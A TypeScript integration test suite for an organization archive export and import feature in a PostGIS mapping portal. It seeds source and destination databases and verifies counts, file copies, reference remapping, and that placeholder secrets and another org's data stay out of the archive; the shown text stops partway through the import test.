// SPDX-License-Identifier: AGPL-3.0-or-later
//
// The organization archive against a real PostGIS (RB-20, #863). Seeds a
// source install with two organizations, builds the archive of one,
// imports it into a second, empty install, and checks: counts and
// features and files match, nothing of the other org is in the archive,
// no secret is, a damaged archive is refused before anything is written,
// a failed import leaves nothing behind, a build that was killed carries
// on from the items it had staged, and an org that is read only can still
// be archived.
//
// Skipped unless TEST_DATABASE_URL is set (needs PostGIS, like the other
// *.pg.spec.ts suites).

import {
  copyFileSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  readdirSync,
  rmSync,
  writeFileSync,
} from 'node:fs';
import { createHash } from 'node:crypto';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { Readable } from 'node:stream';
import { Pool } from 'pg';
import { PrismaPg } from '@prisma/adapter-pg';
import { PrismaClient } from '@prisma/client';

import { DataLayerEngine } from '../engine/data-layer.js';
import { EngineService } from '../engine/engine.service.js';
import { TileCacheService } from '../engine/tile-cache.service.js';
import { OrgExportService } from '../org-export/org-export.service.js';
import { OrgExportWorker } from '../org-export/org-export.worker.js';
import { ZipWriter } from '../org-export/zip-writer.js';
import type { PrismaService } from '../prisma/prisma.service.js';
import { storageKey } from '../storage/object-keys.js';
import { StorageService, type AssetKind } from '../storage/storage.service.js';
import { applyTestMigrations } from '../testing/apply-test-migrations.js';
import { scheduledRunBlockedReason } from '../scripts/script-provenance.js';
import { ARCHIVE_FORMAT, ArchiveError, checkReadableVersion } from './archive-format.js';
import { buildArchive } from './archive-builder.js';
import { createArchiveSource } from './archive-source.js';
import { ArchiveImportService } from './archive-importer.js';
import { ZipReader } from './zip-reader.js';

const TEST_URL = process.env.TEST_DATABASE_URL;
const d = TEST_URL ? describe : describe.skip;

jest.setTimeout(300_000);

const ORG_A = '51000000-0000-4000-8000-00000000000a';
const ORG_B = '51000000-0000-4000-8000-00000000000b';
const ORG_DST = '51000000-0000-4000-8000-0000000000d1';
const ADMIN_A = '52000000-0000-4000-8000-00000000000a';
const VIEWER_A = '52000000-0000-4000-8000-0000000000a1';
const ALICE_A = '52000000-0000-4000-8000-0000000000a2';
const GONE_A = '52000000-0000-4000-8000-0000000000a3';
const ADMIN_B = '52000000-0000-4000-8000-00000000000b';
const DST_ADMIN = '52000000-0000-4000-8000-0000000000d1';
const DST_VIEWER = '52000000-0000-4000-8000-0000000000d2';
const LAYERS_A = '53000000-0000-4000-8000-00000000000a';
const LAYERS_B = '53000000-0000-4000-8000-00000000000b';
const FILE_A = '53000000-0000-4000-8000-0000000000a1';
const MAP_A = '53000000-0000-4000-8000-0000000000a2';
const FOLDER_A = '53000000-0000-4000-8000-0000000000a3';
const FORM_A = '53000000-0000-4000-8000-0000000000a4';
const MAP_B = '53000000-0000-4000-8000-0000000000b2';
const PUBLIC_B = '53000000-0000-4000-8000-0000000000b9';
const GROUP_A = '54000000-0000-4000-8000-00000000000a';
const GROUP_B = '54000000-0000-4000-8000-00000000000b';

const FILE_KEY = `item-file/o/${ORG_A}/eeeeeeee-eeee-4eee-8eee-eeeeeeeeeeee`;
const OLD_FILE_KEY = 'item-file/11111111-1111-4111-8111-111111111111'; // an older key, named only in item data
const ORPHAN_KEY = `item-file/o/${ORG_A}/99999999-9999-4999-8999-999999999999`; // in the ledger, named nowhere
const ATT_OK = `feature-attachment/o/${ORG_A}/aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa`;
const ATT_MISSING = `feature-attachment/o/${ORG_A}/bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb`;
const ATT_B = `feature-attachment/o/${ORG_B}/dddddddd-dddd-4ddd-8ddd-dddddddddddd`;
const ATT_ATTR = `feature-attachment/o/${ORG_A}/ffffffff-ffff-4fff-8fff-ffffffffffff`; // named only in a feature's attributes
const THUMB_KEY = `item-thumb/o/${ORG_A}/12121212-1212-4212-8212-121212121212`;
const ICON_KEY = `map-icon/o/${ORG_A}/34343434-3434-4434-8434-343434343434.png`;
const FEATURE_ID = '55000000-0000-4000-8000-000000000001';

const PHOTO_ATTRS = JSON.stringify([
  {
    name: 'field photo.jpg',
    mimeType: 'image/jpeg',
    sizeBytes: 10,
    key: ATT_ATTR,
    url: `/api/portal/storage/${ATT_ATTR}`,
  },
]);

const PNG = Buffer.concat([
  Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
  Buffer.from('icon-bytes'),
]);

function layersData() {
  return {
    version: 3,
    layers: [
      {
        id: 'parcels',
        name: 'Parcels',
        geometryType: 'polygon',
        fields: [
          { name: 'owner_name', label: 'Owner', type: 'string', nullable: true },
          { name: 'acres', label: 'Acres', type: 'number', nullable: true },
          { name: 'taxable', label: 'Taxable', type: 'boolean', nullable: true },
        ],
      },
      {
        id: 'visits',
        name: 'Visits',
        geometryType: null,
        fields: [{ name: 'note', label: 'Note', type: 'string', nullable: true }],
      },
      {
        id: 'poi',
        name: 'POI',
        geometryType: 'point',
        fields: [
          { name: 'kind', label: 'Kind', type: 'string', nullable: true },
          { name: 'tags', label: 'Tags', type: 'multi_select', nullable: true },
        ],
      },
    ],
  };
}

d('org archive', () => {
  const srcName = 'gg_archive_src';
  const dstName = 'gg_archive_dst';
  const urlFor = (db: string) => {
    const u = new URL(TEST_URL!);
    u.pathname = `/${db}`;
    return u.toString();
  };
  const srcUrl = urlFor(srcName);
  const dstUrl = urlFor(dstName);
  const previousDatabaseUrl = process.env.DATABASE_URL;
  const work = mkdtempSync(join(tmpdir(), 'org-archive-pg-'));

  let src: Pool;
  let dst: Pool;
  let prisma: PrismaClient;
  let prismaDst: PrismaClient;
  let engine: DataLayerEngine;
  let engineDst: DataLayerEngine;
  const objects = new Map<string, Buffer>(); // source install storage
  const dstObjects = new Map<string, Buffer>(); // destination install storage
  const dstDeleted: string[] = [];
  const counts: Record<string, number> = { parcels: 130, visits: 7, poi: 31 };

  const openSrcObject = async (key: string) => {
    const buf = objects.get(key);
    if (!buf) throw Object.assign(new Error('missing'), { name: 'NoSuchKey' });
    return { body: Readable.from([buf]), size: buf.length };
  };

  const fakeStorage = {
    async uploadLocalFile(
      kind: AssetKind,
      owner: { orgId: string },
      path: string,
    ): Promise<{ key: string; publicUrl: string }> {
      const key = storageKey(kind as never, owner.orgId);
      dstObjects.set(key, readFileSync(path));
      return {
        key,
        publicUrl: StorageService.isPrivateKind(kind)
          ? StorageService.privateApiUrl(kind, key)
          : `http://files.test/b/${key}`,
      };
    },
    async uploadBuffer(
      kind: AssetKind,
      owner: { orgId: string },
      body: Buffer,
      _ct: string,
      suffix: '' | '.png' | '.geojson' = '',
    ) {
      const key = storageKey(kind as never, owner.orgId, suffix);
      dstObjects.set(key, body);
      return { key, publicUrl: `http://files.test/b/${key}` };
    },
    async deleteObject(key: string) {
      dstDeleted.push(key);
      return dstObjects.delete(key);
    },
  } as unknown as StorageService;

  async function seedFeatures(itemId: string, owner: string, tag: string, db: DataLayerEngine) {
    const principal = { sub: owner, displayName: 'seed' };
    const inputs = (layerId: string, n: number) =>
      Array.from({ length: n }, (_, i) => ({
        itemId,
        layerId,
        principal,
        globalId: i === 0 && layerId === 'parcels' ? FEATURE_ID : undefined,
        properties:
          layerId === 'parcels'
            ? {
                // The first alpha parcel holds a map-path form photo: a descriptor in its
                // attributes with no attachment row of its own (ATT_ATTR is in no registry or ledger).
                owner_name:
                  tag === 'alpha' && i === 0
                    ? PHOTO_ATTRS
                    : `${tag} owner ${i}`,
                acres: i + 0.25,
                taxable: i % 2 === 0,
              }
            : layerId === 'visits'
              ? { note: `${tag} visit ${i}` }
              : { kind: `${tag} poi ${i}`, tags: ['a', `b,${i}`] },
        geometry:
          layerId === 'parcels'
            ? {
                type: i % 2 ? 'Polygon' : 'MultiPolygon',
                coordinates:
                  i % 2
                    ? [
                        [
                          [0, i],
                          [1, i],
                          [1, i + 1],
                          [0, i],
                        ],
                      ]
                    : [
                        [
                          [
                            [0, i],
                            [1, i],
                            [1, i + 1],
                            [0, i],
                          ],
                        ],
                      ],
              }
            : layerId === 'poi'
              ? { type: 'Point', coordinates: [i / 10, 1] }
              : null,
      }));
    for (const layerId of ['parcels', 'visits', 'poi']) {
      await db.writeFeaturesCreate(inputs(layerId, counts[layerId]!) as never);
    }
    // One deleted feature: it must not be archived.
    const [gone] = await db.writeFeaturesCreate(inputs('poi', 1) as never);
    await db.writeFeatureDelete?.({
      itemId,
      layerId: 'poi',
      globalId: gone!.globalId,
      principal,
    } as never);
  }

  async function allFeatures(db: DataLayerEngine, itemId: string, layerId: string, table = false) {
    const out = new Map<string, { geometry: unknown; properties: Record<string, unknown> }>();
    for await (const batch of db.iterateFeatures({
      itemId,
      layerId,
      pageSize: 500,
      ...(table ? { isTable: true } : {}),
    })) {
      for (const f of batch) {
        // Editor tracking (who and when, the observation id) is the import's own, not the source's.
        const properties = Object.fromEntries(
          Object.entries(f.properties).filter(([k]) => !k.startsWith('_')),
        );
        out.set(f.id, { geometry: f.geometry, properties });
      }
    }
    return out;
  }

  beforeAll(async () => {
    const admin = new Pool({ connectionString: TEST_URL, max: 1 });
    for (const db of [srcName, dstName]) {
      await admin.query(`DROP DATABASE IF EXISTS ${db}`);
      await admin.query(`CREATE DATABASE ${db}`);
    }
    await admin.end();
    for (const url of [srcUrl, dstUrl])
      applyTestMigrations(url, join(__dirname, '../../prisma/migrations'));
    src = new Pool({ connectionString: srcUrl, max: 4 });
    dst = new Pool({ connectionString: dstUrl, max: 4 });
    prisma = new PrismaClient({ adapter: new PrismaPg({ connectionString: srcUrl, max: 4 }) });
    prismaDst = new PrismaClient({ adapter: new PrismaPg({ connectionString: dstUrl, max: 4 }) });
    engine = new DataLayerEngine(
      new EngineService(prisma as unknown as PrismaService),
      prisma as unknown as PrismaService,
      new TileCacheService(),
    );
    engineDst = new DataLayerEngine(
      new EngineService(prismaDst as unknown as PrismaService),
      prismaDst as unknown as PrismaService,
      new TileCacheService(),
    );

    // ---- source install: two orgs ----
    for (const [id, slug, name] of [
      [ORG_A, 'org-a', 'Acme Maps'],
      [ORG_B, 'org-b', 'SECRET-BETA Org'],
    ] as const) {
      await src.query(
        `INSERT INTO organization (id, slug, name, landing_title, time_zone) VALUES ($1, $2, $3, $4, 'America/Denver')`,
        [id, slug, name, `${name} landing`],
      );
    }
    const users: Array<[string, string, string, string, string]> = [
      [ADMIN_A, ORG_A, 'admin-a', 'admin', 'admin-a@example.test'],
      [VIEWER_A, ORG_A, 'viewer-a', 'viewer', 'viewer-a@example.test'],
      [ALICE_A, ORG_A, 'alice', 'contributor', 'alice@example.test'],
      [GONE_A, ORG_A, 'gone-a', 'viewer', 'gone-a@example.test'],
      [ADMIN_B, ORG_B, 'admin-b', 'admin', 'SECRET-BETA-admin@example.test'],
    ];
    for (const [id, org, name, role, email] of users) {
      await src.query(
        `INSERT INTO "user" (id, org_id, username, email, full_name, org_role, deleted_at)
         VALUES ($1, $2, $3, $4, $3, $5::"OrgRole", CASE WHEN $3 = 'gone-a' THEN now() ELSE NULL END)`,
        [id, org, name, email, role],
      );
    }
    await src.query(
      `INSERT INTO user_capability_override (user_id, capability, enabled, granted_by) VALUES ($1, 'ai.use', true, $2)`,
      [ALICE_A, ADMIN_A],
    );
    await src.query(
      `INSERT INTO "group" (id, org_id, title, owner_id) VALUES ($1, $2, 'Field crew', $3), ($4, $5, 'SECRET-BETA crew', $6)`,
      [GROUP_A, ORG_A, ADMIN_A, GROUP_B, ORG_B, ADMIN_B],
    );
    await src.query(
      `INSERT INTO group_member (group_id, user_id, role) VALUES ($1, $2, 'member'), ($1, $3, 'admin')`,
      [GROUP_A, VIEWER_A, ALICE_A],
    );

    const item = (
      id: string,
      org: string,
      owner: string,
      type: string,
      title: string,
      data: unknown,
      extra: { thumb?: string; access?: string; seed?: string } = {},
    ) =>
      src.query(
        `INSERT INTO item (id, org_id, owner_id, type, title, data_json, thumbnail_url, access, seed_kind, updated_at)
         VALUES ($1, $2, $3, $4::"ItemType", $5, $6::jsonb, $7, COALESCE($8, 'private')::"ItemAccess", $9, now())`,
        [
          id,
          org,
          owner,
          type,
          title,
          JSON.stringify(data),
          extra.thumb ?? null,
          extra.access ?? null,
          extra.seed ?? null,
        ],
      );
    await item(LAYERS_A, ORG_A, ADMIN_A, 'data-layer', 'Alpha data', layersData());
    await item(LAYERS_B, ORG_B, ADMIN_B, 'data-layer', 'SECRET-BETA data', layersData());
    await item(FILE_A, ORG_A, ADMIN_A, 'file', 'Report', {
      storageKey: FILE_KEY,
      fileName: 'report.pdf',
    });
    await item(
      MAP_A,
      ORG_A,
      ALICE_A,
      'map',
      'Alpha map',
      {
        layers: [{ id: 'l1', itemId: LAYERS_A, layerId: 'parcels' }],
        attachedReport: `/api/portal/storage/private/${FILE_KEY}`,
        legacyFile: OLD_FILE_KEY,
        connection: {
          apiKey: 'sk-live-should-not-leave',
          url: 'https://example.test/wms?token=URLSECRET&x=1',
        },
        theme: { tokens: { brand: '#fff' } },
        externalOrgItem: PUBLIC_B,
      },
      { thumb: `http://files.test/b/${THUMB_KEY}`, access: 'org' },
    );
    await item(FOLDER_A, ORG_A, ADMIN_A, 'folder', 'A folder', { childItemIds: [LAYERS_A, MAP_A] });
    await item(FORM_A, ORG_A, ADMIN_A, 'form', 'Survey form', { fields: [] });
    await item(MAP_B, ORG_B, ADMIN_B, 'map', 'SECRET-BETA map', { layers: [{ itemId: LAYERS_B }] });
    await item(PUBLIC_B, ORG_B, ADMIN_B, 'map', 'SECRET-BETA public map', {}, { access: 'public' });
    await src
      .query(
        `INSERT INTO item_credential (item_id, ciphertext, iv) SELECT $1, 'c2VjcmV0', 'aXY=' WHERE EXISTS (SELECT 1 FROM information_schema.tables WHERE table_name='item_credential')`,
        [MAP_A],
      )
      .catch(() => undefined);
    await item(
      '53000000-0000-4000-8000-0000000000c1',
      ORG_A,
      ADMIN_A,
      'basemap',
      'Starter basemap',
      {},
      { seed: 'osm-standard' },
    );

    for (const [id, k] of [
      [LAYERS_A, 'edit'],
      [MAP_A, 'view'],
    ] as const) {
      await src.query(
        `INSERT INTO item_share (item_id, principal_type, principal_id, permission) VALUES ($1, 'group', $2, $3::"SharePermission")`,
        [id, GROUP_A, k],
      );
    }
    await src.query(
      `INSERT INTO item_share (item_id, principal_type, principal_id, permission, row_scope) VALUES ($1, 'user', $2, 'view', 'own')`,
      [LAYERS_A, ALICE_A],
    );

    objects.set(FILE_KEY, Buffer.from('%PDF-A report'));
    objects.set(OLD_FILE_KEY, Buffer.from('older key file'));
    objects.set(ORPHAN_KEY, Buffer.from('in the ledger only'));
    objects.set(ATT_OK, Buffer.from('photo bytes'));
    objects.set(ATT_ATTR, Buffer.from('attr photo'));
    objects.set(ATT_B, Buffer.from('SECRET-BETA photo'));
    objects.set(THUMB_KEY, Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"></svg>'));
    objects.set(ICON_KEY, PNG);
    for (const [key, org, kind] of [
      [ORPHAN_KEY, ORG_A, 'item-file'],
      [FILE_KEY, ORG_A, 'item-file'],
      [ATT_OK, ORG_A, 'feature-attachment'],
      [ATT_B, ORG_B, 'feature-attachment'],
    ] as const) {
      await src.query(
        `INSERT INTO storage_object (key, org_id, kind, bytes) VALUES ($1, $2, $3, 10)`,
        [key, org, kind],
      );
    }
    const attachment = (itemId: string, key: string, name: string, by: string) =>
      src.query(
        `INSERT INTO feature_attachment (item_id, layer_id, feature_id, file_name, mime, size_bytes, storage_key, storage_url, created_by)
         VALUES ($1, 'parcels', $2, $3, 'image/jpeg', 11, $4, 'x', $5)`,
        [itemId, FEATURE_ID, name, key, by],
      );
    await attachment(LAYERS_A, ATT_OK, 'photo 1.jpg', ADMIN_A);
    await attachment(LAYERS_A, ATT_MISSING, 'lost.jpg', ADMIN_A);
    await attachment(LAYERS_B, ATT_B, 'beta.jpg', ADMIN_B);

    const thread = await src.query(
      `INSERT INTO comment_thread (item_id, parent_kind, parent_id, created_by) VALUES ($1::uuid, 'map', $1::text, $2) RETURNING id`,
      [MAP_A, VIEWER_A],
    );
    await src.query(
      `INSERT INTO comment (thread_id, author_id, body) VALUES ($1, $2, 'Looks right'), ($1, $3, 'Thanks')`,
      [thread.rows[0].id, VIEWER_A, ADMIN_A],
    );
    await src.query(
      `INSERT INTO form_submission (form_id, org_id, client_id, schema_version, response, submitted_by, captured_at)
       VALUES ($1, $2, 'c-1', 1, $3::jsonb, $4, now()), ($1, $2, 'c-2', 1, '{"q":"b"}'::jsonb, NULL, now())`,
      [FORM_A, ORG_A, JSON.stringify({ q: 'a', photo: ATT_OK }), ALICE_A],
    );
    await src.query(
      `INSERT INTO map_icon_upload (storage_key, storage_url, label, file_name, size_bytes, org_id, created_by) VALUES ($1, $2, 'Pin', 'pin.png', $3, $4, $5)`,
      [ICON_KEY, `http://files.test/b/${ICON_KEY}`, PNG.length, ORG_A, ADMIN_A],
    );
    await src.query(
      `INSERT INTO api_key (user_id, name, token_hash, prefix) VALUES ($1, 'nightly', 'HASH-MUST-NOT-LEAVE', 'gg_abcd')`,
      [ADMIN_A],
    );
    await src.query(
      `INSERT INTO admin_audit_event (id, org_id, actor_user_id, action, target_type, target_id, outcome) VALUES (gen_random_uuid(), $1, $2, 'user.role', 'user', $3, 'succeeded')`,
      [ORG_A, ADMIN_A, VIEWER_A],
    );

    await seedFeatures(LAYERS_A, ADMIN_A, 'alpha', engine);
    await seedFeatures(LAYERS_B, ADMIN_B, 'SECRET-BETA', engine);

    // ---- destination: an empty self-hosted install ----
    await dst.query(
      `INSERT INTO organization (id, slug, name) VALUES ($1, 'selfhost', 'Self host')`,
      [ORG_DST],
    );
    await dst.query(
      `INSERT INTO "user" (id, org_id, username, email, full_name, org_role) VALUES ($1, $2, 'root', 'root@example.test', 'Root', 'admin'), ($3, $2, 'viewer-existing', 'Viewer-A@example.test', 'Viewer', 'viewer')`,
      [DST_ADMIN, ORG_DST, DST_VIEWER],
    );
    await dst.query(
      `INSERT INTO item (id, org_id, owner_id, type, title, data_json, seed_kind, updated_at) VALUES ($1, $2, $3, 'basemap', 'Existing starter', '{}'::jsonb, 'osm-standard', now())`,
      ['53000000-0000-4000-8000-0000000000e1', ORG_DST, DST_ADMIN],
    );
    process.env.DATABASE_URL = dstUrl;
  });

  afterAll(async () => {
    if (previousDatabaseUrl === undefined) delete process.env.DATABASE_URL;
    else process.env.DATABASE_URL = previousDatabaseUrl;
    await prisma?.$disconnect();
    await prismaDst?.$disconnect();
    await src?.end();
    await dst?.end();
    rmSync(work, { recursive: true, force: true });
  });

  const sourceFor = (db: PrismaClient, eng: DataLayerEngine, orgId: string) =>
    createArchiveSource(db as unknown as PrismaService, eng, openSrcObject, orgId);

  let archivePath = '';
  let firstManifest: Awaited<ReturnType<typeof buildArchive>>['manifest'];

  function importer(): ArchiveImportService {
    return new ArchiveImportService(prismaDst as unknown as PrismaService, fakeStorage, engineDst);
  }

  it('archives an org: counts, files and checksums are right, and nothing of the other org or any secret is in it', async () => {
    archivePath = join(work, 'org-a.zip');
    const r = await buildArchive({
      source: sourceFor(prisma, engine, ORG_A),
      stateDir: join(work, 'state-a'),
      zipPath: archivePath,
      portalVersion: '0.0.0-test',
    });
    firstManifest = r.manifest;
    const c = r.manifest.counts;
    expect(r.manifest.format).toBe(ARCHIVE_FORMAT);
    expect(c.items).toBe(6); // layers, file, map, folder, form, basemap
    expect(c.layers).toBe(3);
    expect(c.features).toBe(counts.parcels! + counts.visits! + counts.poi!);
    expect(c.users).toBe(4); // includes the one that was deleted
    expect(c.groups).toBe(1);
    expect(c.groupMembers).toBe(2);
    expect(c.attachments).toBe(2); // the one whose file is missing is listed, not carried
    expect(c.commentThreads).toBe(1);
    expect(c.comments).toBe(2);
    expect(c.formSubmissions).toBe(2);
    expect(c.apiKeys).toBe(1);
    expect(c.auditEvents).toBe(1);
    expect(c.mapIcons).toBe(1);
    // Files: referenced by item data (new and older keys), attachment, thumbnail, icon, and the ledger-only one.
    const keys = r.manifest.objects.map((o) => o.key).sort();
    expect(keys).toEqual([ATT_ATTR, ATT_OK, FILE_KEY, ICON_KEY, OLD_FILE_KEY, ORPHAN_KEY, THUMB_KEY].sort());
    expect(r.manifest.warnings.join('\n')).toMatch(/lost|could not be read/i);
    expect(r.manifest.externalReferences).toEqual([PUBLIC_B]);

    // Every file the manifest lists is in the zip with the size and checksum it says.
    const reader = await ZipReader.open(archivePath);
    try {
      for (const e of r.manifest.entries) expect(reader.entry(e.path).size).toBe(e.size);
      // Nothing of org B, and no secret, anywhere in any file (parquet and zip bytes included).
      const forbidden = [
        'SECRET-BETA',
        'sk-live-should-not-leave',
        'URLSECRET',
        'HASH-MUST-NOT-LEAVE',
        ORG_B,
        ADMIN_B,
        LAYERS_B,
        MAP_B,
        'c2VjcmV0',
      ];
      for (const name of reader.entries.keys()) {
        if (name === `items/${MAP_A}/item.json`) continue; // checked on its own below: it names PUBLIC_B on purpose
        const text = (await reader.buffer(name)).toString('latin1');
        for (const f of forbidden) {
          if (f === 'SECRET-BETA' && name === 'manifest.json') continue;
          expect([name, text.includes(f)]).toEqual([name, false]);
        }
      }
      const mapItem = JSON.parse(
        (await reader.buffer(`items/${MAP_A}/item.json`)).toString('utf8'),
      );
      expect(JSON.stringify(mapItem)).not.toMatch(/sk-live-should-not-leave|URLSECRET|SECRET-BETA/);
      expect(mapItem.data.connection.apiKey).toBe('[removed]');
      expect(mapItem.data.theme.tokens).toEqual({ brand: '#fff' });
      const manifestText = (await reader.buffer('manifest.json')).toString('utf8');
      expect(manifestText).not.toContain(ORG_B);
      const apiKeys = JSON.parse((await reader.buffer('api-keys.json')).toString('utf8'));
      expect(apiKeys).toHaveLength(1);
      expect(apiKeys[0]).not.toHaveProperty('tokenHash');
    } finally {
      await reader.close();
    }
  });

  it('a dry run reports what would happen and writes nothing', async () => {
    const before = await dst.query(
      'SELECT (SELECT count(*) FROM item) i, (SELECT count(*) FROM "user") u, (SELECT count(*) FROM "group") g',
    );
    const report = await importer().run({ archivePath, apply: false, log: () => undefined });
    expect(report.dryRun).toBe(true);
    expect(report.target.orgId).toBe(ORG_DST);
    expect(report.willCreate.items).toBe(5); // the starter basemap already exists there
    expect(report.matched).toMatchObject({ users: 1, starterItems: 1 });
    expect(report.willCreate.users).toBe(3); // admin-a, alice, and the one that was deleted
    expect(report.usersCreatedDisabled).toBe(2);
    expect(report.willCreate.features).toBe(counts.parcels! + counts.visits! + counts.poi!);
    expect(report.idClashes).toEqual({ items: 0, groups: 0, users: 0 });
    expect(report.organizationSettings.applied).toBe(false); // the target already has an item
    expect(report.skipped.find((s) => s.what === 'API keys')?.count).toBe(1);
    expect(report.checksums.filesChecked).toBe(firstManifest.entries.length);
    const after = await dst.query(
      'SELECT (SELECT count(*) FROM item) i, (SELECT count(*) FROM "user") u, (SELECT count(*) FROM "group") g',
    );
    expect(after.rows[0]).toEqual(before.rows[0]);
    expect(dstObjects.size).toBe(0);
  });

  it('imports into an empty install: items, features, files, sharing, groups and comments all match, and references are remapped', async () => {
    const report = await importer().run({ archivePath, apply: true, log: () => undefined });
    expect(report.result?.created).toMatchObject({
      users: 3,
      groups: 1,
      groupMembers: 2,
      items: 5,
      shares: 3,
      attachments: 1,
      commentThreads: 1,
      comments: 2,
      formSubmissions: 2,
      mapIcons: 1,
    });
    expect(report.result?.featuresLoaded).toBe(counts.parcels! + counts.visits! + counts.poi!);

    // Features, per layer: same ids, geometry and properties.
    for (const [layer, table] of [
      ['parcels', false],
      ['visits', true],
      ['poi', false],
    ] as const) {
      const a = await allFeatures(engine, LAYERS_A, layer, table);
      const b = await allFeatures(engineDst, LAYERS_A, layer, table);
      expect(b.size).toBe(counts[layer]);
      expect(new Set(b.keys())).toEqual(new Set(a.keys()));
      for (const [id, f] of a) {
        if (layer === 'parcels' && id === FEATURE_ID) {
          // The photo descriptor is rewritten to the copied file; checked below.
          const { owner_name: _o1, ...rest } = f.properties;
          const { owner_name: _o2, ...restB } = b.get(id)!.properties;
          expect(restB).toEqual(rest);
          expect(b.get(id)!.geometry).toEqual(f.geometry);
        } else {
          expect(b.get(id)).toEqual(f);
        }
      }
    }
    expect((await allFeatures(engineDst, LAYERS_A, 'parcels')).has(FEATURE_ID)).toBe(true);

    // Items: kept ids (all free), type and title and owner mapped.
    const items = await dst.query(
      `SELECT id, title, type::text, owner_id FROM item WHERE org_id = $1 ORDER BY title`,
      [ORG_DST],
    );
    expect(items.rows.map((r) => r.title)).toEqual([
      'A folder',
      'Alpha data',
      'Alpha map',
      'Existing starter',
      'Report',
      'Survey form',
    ]);
    const mapRow = (
      await dst.query(`SELECT data_json, thumbnail_url, owner_id FROM item WHERE id = $1`, [MAP_A])
    ).rows[0];
    expect(mapRow.data_json.layers[0].itemId).toBe(LAYERS_A);
    const [newFileKey] = [...dstObjects.keys()].filter(
      (k) =>
        k.startsWith('item-file/') &&
        k.includes(ORG_DST) &&
        dstObjects.get(k)!.toString() === '%PDF-A report',
    );
    expect(newFileKey).toBeDefined();
    expect(mapRow.data_json.attachedReport).toBe(
      StorageService.privateApiUrl('item-file', newFileKey!),
    );
    const oldKeyNew = [...dstObjects.entries()].find(
      ([, v]) => v.toString() === 'older key file',
    )![0];
    expect(mapRow.data_json.legacyFile).toBe(oldKeyNew);
    expect(mapRow.data_json.connection.apiKey).toBe('[removed]');
    const thumbNew = [...dstObjects.entries()].find(([k]) => k.startsWith('item-thumb/'))![0];
    expect(mapRow.thumbnail_url).toBe(`http://files.test/b/${thumbNew}`);
    const folder = (await dst.query(`SELECT data_json FROM item WHERE title = 'A folder'`)).rows[0];
    expect(folder.data_json.childItemIds).toEqual([LAYERS_A, MAP_A]);
    const fileItem = (await dst.query(`SELECT data_json FROM item WHERE id = $1`, [FILE_A]))
      .rows[0];
    expect(fileItem.data_json.storageKey).toBe(newFileKey);

    // The file's bytes arrived under the target org's own key layout; the ledger-only file came too.
    for (const key of dstObjects.keys()) expect(key.includes(`/o/${ORG_DST}/`)).toBe(true);
    expect([...dstObjects.values()].map((v) => v.toString('latin1')).sort()).toEqual(
      [
        '%PDF-A report',
        'older key file',
        'in the ledger only',
        'photo bytes',
        'attr photo',
        '<svg xmlns="http://www.w3.org/2000/svg"></svg>',
        PNG.toString('latin1'),
      ].sort(),
    );
    const att = (
      await dst.query(
        `SELECT storage_key, storage_url, file_name FROM feature_attachment WHERE item_id = $1`,
        [LAYERS_A],
      )
    ).rows;
    expect(att).toHaveLength(1);
    expect(dstObjects.get(att[0].storage_key)!.toString()).toBe('photo bytes');
    // The feature's own photo descriptor names the copied file, not the old key.
    const photoFeature = (await allFeatures(engineDst, LAYERS_A, 'parcels')).get(FEATURE_ID)!;
    const photo = (JSON.parse(String(photoFeature.properties.owner_name)) as Array<{
      key: string;
      url: string;
    }>)[0]!;
    expect(photo.key).not.toBe(ATT_ATTR);
    expect(photo.key.includes(`/o/${ORG_DST}/`)).toBe(true);
    expect(photo.url).toContain(photo.key);
    expect(dstObjects.get(photo.key)!.toString()).toBe('attr photo');
    expect(att[0].storage_url).toBe(
      StorageService.privateApiUrl('feature-attachment', att[0].storage_key),
    );
    const icon = (await dst.query(`SELECT storage_key FROM map_icon_upload`)).rows;
    expect(icon).toHaveLength(1);
    expect(icon[0].storage_key.endsWith('.png')).toBe(true);
    expect(dstObjects.get(icon[0].storage_key)).toEqual(PNG);

    // People: one matched by email (no new row), the rest created disabled.
    const people = (
      await dst.query(
        `SELECT username, email, org_id, disabled_at IS NOT NULL AS disabled, deleted_at IS NOT NULL AS deleted FROM "user" ORDER BY username`,
      )
    ).rows;
    expect(people.map((p) => p.username)).toEqual([
      'admin-a',
      'alice',
      'gone-a',
      'root',
      'viewer-existing',
    ]);
    expect(people.every((p) => p.org_id === ORG_DST)).toBe(true);
    expect(Object.fromEntries(people.map((p) => [p.username, p.disabled]))).toEqual({
      'admin-a': true,
      alice: true,
      'gone-a': false,
      root: false,
      'viewer-existing': false,
    });
    expect(people.find((p) => p.username === 'gone-a')!.deleted).toBe(true);
    // The created people wait for an invite (the Keycloak sync leaves them alone).
    const waiting = (
      await dst.query(`SELECT username FROM "user" WHERE pending_invite_at IS NOT NULL ORDER BY username`)
    ).rows.map((r) => r.username);
    expect(waiting).toEqual(['admin-a', 'alice']);
    expect(
      (await dst.query(`SELECT count(*)::int n FROM user_capability_override`)).rows[0].n,
    ).toBe(1);

    // Groups and sharing: the matched person is a member under their existing id.
    const members = (
      await dst.query(
        `SELECT user_id, role::text FROM group_member WHERE group_id = $1 ORDER BY role`,
        [GROUP_A],
      )
    ).rows;
    expect(members.map((m) => m.user_id).sort()).toEqual([ALICE_A, DST_VIEWER].sort());
    const shares = (
      await dst.query(
        `SELECT item_id, principal_type::text, principal_id, permission::text, row_scope::text FROM item_share ORDER BY item_id, principal_type`,
      )
    ).rows;
    expect(shares).toHaveLength(3);
    expect(shares.find((s) => s.principal_type === 'user')).toMatchObject({
      principal_id: ALICE_A,
      permission: 'view',
      row_scope: 'own',
    });
    expect(
      shares.filter((s) => s.principal_type === 'group').every((s) => s.principal_id === GROUP_A),
    ).toBe(true);

    // Comments and form answers.
    const comments = (
      await dst.query(
        `SELECT c.body, t.item_id FROM comment c JOIN comment_thread t ON t.id = c.thread_id ORDER BY c.body`,
      )
    ).rows;
    expect(comments.map((c) => c.body)).toEqual(['Looks right', 'Thanks']);
    expect(comments.every((c) => c.item_id === MAP_A)).toBe(true);
    const subs = (
      await dst.query(
        `SELECT client_id, response, submitted_by FROM form_submission ORDER BY client_id`,
      )
    ).rows;
    expect(subs).toHaveLength(2);
    expect(subs[0].response.photo).toBe(att[0].storage_key);
    // Secrets: nothing from the credential table or API keys came across.
